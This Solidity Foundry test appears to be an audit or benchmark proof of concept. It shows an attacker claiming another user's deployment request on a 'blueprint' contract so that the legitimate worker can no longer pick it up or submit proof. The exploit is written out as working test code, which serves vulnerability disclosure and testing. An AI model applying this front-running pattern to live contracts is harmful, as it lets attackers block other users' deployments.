// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_542_L02_r1 is ExhibitHarness {
    address internal constant USER = address(0xB0B);
    address internal constant WORKER = address(0x1234567890123456789012345678901234567890);

    function _createDeploymentRequest(address user, bytes32 pid, string memory proposal)
        private
        returns (bytes32 req)
    {
        vm.prank(user);
        req = blueprint.createProjectIDAndDeploymentRequest(pid, proposal, "https://server.example");
    }

    function exploit() internal override {
        _impact("token_decimals", 18);

        address attacker = vm.addr(0xBEEF);
        _attacker(attacker);

        bytes32 pidA = keccak256("projectA");
        bytes32 pidB = keccak256("projectB");

        bytes32 reqA = _createDeploymentRequest(USER, pidA, "proposalA");
        bytes32 reqB = _createDeploymentRequest(USER, pidB, "proposalB");

        vm.prank(WORKER);
        bool okBefore = _probe(
            "workerPickup",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", pidA, reqA)
        );
        assertTrue(okBefore, "legitimate worker pickup before attack failed");

        vm.prank(attacker);
        blueprint.submitDeploymentRequest(pidB, reqB);

        vm.prank(WORKER);
        bool okAfter = _probe(
            "workerPickup",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", pidB, reqB)
        );
        assertFalse(okAfter, "legitimate worker pickup after attack unexpectedly succeeded");

        vm.prank(WORKER);
        vm.expectRevert(bytes("Wrong worker address"));
        blueprint.submitProofOfDeployment(pidB, reqB, "proof");
    }
}
